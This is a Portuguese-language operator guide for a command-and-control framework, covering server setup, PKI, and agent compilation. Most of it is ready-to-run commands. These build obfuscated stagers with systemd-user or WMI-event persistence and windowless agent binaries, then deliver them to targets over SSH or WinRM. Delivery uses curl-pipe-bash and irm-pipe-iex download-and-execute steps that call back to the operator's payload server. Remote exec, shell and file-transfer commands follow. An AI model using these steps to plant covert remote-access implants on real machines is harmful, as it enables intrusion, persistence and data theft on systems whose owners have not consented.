# C2 Framework - Guia de Instalação e Operação

## Visão Geral
Framework C2 com mTLS, agente unificado (Linux/Windows), dashboard HTMX, auditoria imutável.
Componentes: C2 Server (TCP/4444), Payload Server (HTTP/8000), Dashboard (HTTP/8080).

O protocolo oficial e a separação entre componentes canônicos e legados estão em [PROTOCOL.md](PROTOCOL.md). Em produção use somente `agent/main.py`, `c2_async_server.py`, `secure_payload_server.py` e `web_dashboard.py`.

---

## 1. Instalação do Servidor (VPS)

### Opção A: Instalação Interativa (Recomendada)
```bash
git clone <repo> /opt/c2
cd /opt/c2
python3 install_server.py
```
O script pergunta: IP público, portas, plataformas, perfil → gera PKI, config, compila agentes, cria systemd, configura firewall, valida.

O instalador cria `/etc/c2-dashboard.env` com `DASHBOARD_PASSWORD` e `DASHBOARD_SECRET`, cria os serviços persistentes `c2-server`, `c2-payload` e `c2-dashboard`, e não usa `--no-auth`.

### Opção B: Manual (Passo a Passo)
```bash
# Dependências
apt update && apt install -y python3 python3-venv python3-pip
python3 -m venv venv
source venv/bin/activate
pip install pyyaml cryptography aiohttp msgpack uvicorn fastapi jinja2 pyjwt httpx

# Quickstart (PKI + config + stagers + servidores)
python3 cli.py quickstart \
  --host SEU_IP_VPS \
  --c2-port 4444 \
  --http-port 8000 \
  --platforms linux,windows \
  --profile stealth

# Compilar agentes standalone
python3 cli.py compile-agent --platform all --clean

# Serviços persistentes
systemctl daemon-reload
systemctl enable --now c2-server c2-payload c2-dashboard
systemctl --no-pager --full status c2-server c2-payload c2-dashboard

# O dashboard deve retornar a página de login, não apenas "OK"
curl -fsS http://127.0.0.1:8080/login | grep -q 'loginForm'

# Validar a cadeia e o fingerprint antes de distribuir agentes
openssl verify -CAfile certs/ca.pem certs/server.pem certs/agents/agent-1.pem
openssl x509 -in certs/server.pem -outform DER | sha256sum
```

### Portas Necessárias
| Serviço | Porta | Protocolo |
|---------|-------|-----------|
| C2 Server | 4444 | TCP (mTLS) |
| Payload Server | 8000 | HTTP |
| Dashboard | 8080 | HTTP |
| SSH | 22 | TCP (admin) |

---

## 2. Gerar Agentes

### Stagers Universais (bash / PowerShell com certs embutidos)
```bash
# Linux
python3 stagers/generate_stager.py \
  --platform linux \
  --server SEU_IP:4444 \
  --ca certs/ca.pem \
  --cert certs/agents/agent-1.pem \
  --key certs/agents/agent-1.key \
  --agent-id 1 \
  --persist systemd_user \
  --obfuscate \
  --output dist/linux_stager.sh

# Windows
python3 stagers/generate_stager.py \
  --platform windows \
  --server SEU_IP:4444 \
  --ca certs/ca.pem \
  --cert certs/agents/agent-2.pem \
  --key certs/agents/agent-2.key \
  --agent-id 2 \
  --persist wmi_event \
  --obfuscate \
  --output dist/win_stager.ps1
```

### Binários Compilados (PyInstaller --onefile --noconsole)
```bash
python3 cli.py compile-agent --platform all --clean
# Saída:
# dist/linux/c2-agent-linux-x86_64
# dist/windows/c2-agent-windows.exe
```

---

## 3. Deploy no Target

O agente **já nasce configurado** com o IP/porta do C2 embutidos. Você só precisa **entregar o comando de instalação** no target.

### Linux (via SSH)
```bash
# Stager universal (curl | bash) — já contém certs + IP:4444 do C2
python3 deploy_agent.py --c2-host 203.0.113.10 --c2-http-port 8000 --delivery-ssh root@192.168.1.50

# Binário compilado (SCP + systemd --user)
python3 deploy_agent.py --c2-host 203.0.113.10 --c2-http-port 8000 --delivery-ssh root@192.168.1.50 --binary
```

### Windows (via WinRM)
```bash
# Stager universal (irm | iex) — requer WinRM HTTPS 5986 + credenciais em WINRM_USER/WINRM_PASS
python3 deploy_agent.py --c2-host 203.0.113.10 --c2-http-port 8000 --delivery-winrm 192.168.1.60
```

| Parâmetro | Significado |
|-----------|-------------|
| `--c2-host` | IP/host **público da VPS** (onde o agente VAI CONECTAR via mTLS 4444) |
| `--c2-http-port` | Porta HTTP do payload server (padrão 8000, onde baixa stager/binário) |
| `--delivery-ssh` | `user@host` do target Linux para entrega via SSH |
| `--delivery-winrm` | Host do target Windows para entrega via WinRM |
| `--binary` | Usa binário compilado (SCP) em vez de stager universal |

---

## 4. Validação Pós-Instalação
```bash
python3 validate.py
```
Verifica: portas TCP/HTTP, stagers, dashboard, certificados, fingerprint, binários, auditoria, systemd.

---

## 5. Operação Diária

### Dashboard
```
http://SEU_IP:8080
Login: admin / changeme
# Mude DASHBOARD_PASSWORD no ambiente
```
- Agents: lista em tempo real via WebSocket
- Commands: exec, download, upload, shell, modules
- Sessions: relatórios HTML/JSON exportáveis
- Audit: logs imutáveis via `cli_audit.py`

### Auditoria Imutável
```bash
# Verificar integridade da chain
python3 cli_audit.py verify --log logs/audit.jsonl

# Últimas 20 entradas
python3 cli_audit.py tail -n 20 --log logs/audit.jsonl

# Exportar para relatório
python3 cli_audit.py export --log logs/audit.jsonl --output relatorio.json --format json
python3 cli_audit.py export --log logs/audit.jsonl --output relatorio.csv --format csv
```

### Logs
```bash
journalctl -u c2-server -f
journalctl -u c2-payload -f
journalctl -u c2-dashboard -f
# Ou arquivos:
tail -f logs/c2_server.log
tail -f logs/payload_server.log
```

---

## 6. Comandos Úteis

| Ação | Comando |
|------|---------|
| Reiniciar tudo | `systemctl restart c2-server c2-payload c2-dashboard` |
| Status | `systemctl status c2-server c2-payload c2-dashboard` |
| Nova PKI | `python3 cli.py setup-pki --output certs --hostname novo-host --agents 10 --no-password` |
| Novo stager | `python3 cli.py generate-stager --platform linux --server IP:4444 --ca certs/ca.pem --cert certs/agents/agent-1.pem --key certs/agents/agent-1.key --agent-id 1 --persist systemd_user --obfuscate` |
| Recompilar agente | `python3 cli.py compile-agent --platform linux --clean` |
| Testes unitários | `python3 cli.py test` |
| Teste integração | `python3 test_quickstart.py` |

---

## 7. Estrutura de Diretórios
```
/opt/c2/
├── certs/              # PKI (CA, server, agents, fingerprint, master.key)
├── dist/               # Stagers (.sh/.ps1) + binários compilados
├── logs/               # Logs JSONL + audit.jsonl
├── sessions/           # Sessões exportadas (JSON)
├── config.yaml         # Config centralizada
├── .quickstart_pids    # PIDs do quickstart
├── venv/               # Virtualenv Python
└── agent/              # Código do agente (core, modules, bootstrap)
```

---

## 8. Segurança Operacional
- **Mude senhas**: `DASHBOARD_PASSWORD`, chaves privadas em `certs/`
- **Rotacione certs**: agents expiram em 30 dias (gere novos com `setup-pki`)
- **Auditoria**: `cli_audit.py verify` antes de cada relatório
- **Cleanup**: `python3 cli.py quickstart` limpa certs/payloads/logs/sessions anteriores
- **Rede**: C2 mTLS (4444) só aceita certs assinados pela CA; Payload (8000) tem rate-limit + auth token

---

## 9. Troubleshooting

| Sintoma | Verificação |
|---------|-------------|
| Agente não conecta | `journalctl -u c2-server` + certs válidos? fingerprint confere? |

### Regras para evitar a falha TLS e o dashboard sem login

1. Nunca iniciar um listener Python genérico na porta 8080. Essa porta deve ser do `web_dashboard.py` via `c2-dashboard.service`.
2. Nunca iniciar o dashboard com `--no-auth` em uma VPS.
3. O login é `admin` e a senha está em `/etc/c2-dashboard.env`; sem `DASHBOARD_PASSWORD`, o login falha.
4. A porta 4444 deve ser iniciada somente por `c2-server.service`; não manter uma cópia manual de `c2_async_server.py` em paralelo.
5. Depois de uma nova PKI, distribuir a mesma `ca.pem` para servidor e agentes, atualizar o fingerprint e validar com `openssl verify` antes de reiniciar.
6. Para endpoint IP, gerar o certificado com `--hostname IP_DA_VPS`; o gerador gravará o IP como `IPAddress` no SAN.
| Stager falha | `curl -v http://IP:8000/linux` → 200 + conteúdo bash? |
| Dashboard 500 | `journalctl -u c2-dashboard` + `python3 cli_audit.py verify` |
| Binário não roda | `file dist/linux/c2-agent-linux-x86_64` → ELF 64-bit? glibc compatível? |
| Windows agent falha | WinRM HTTPS 5986 aberto? Credenciais corretas? `irm http://IP:8000/win` funciona no target? |

---

## 10. Referência Rápida de Arquivos
```
install_server.py    # Instalação interativa VPS
deploy_agent.py      # Deploy SSH/WinRM
validate.py          # Validação completa
cli_audit.py         # CLI auditoria
cli.py               # Launcher principal (quickstart, compile, server, etc.)
config.yaml          # Configuração
audit_log.py         # Log imutável (hash chain)
```
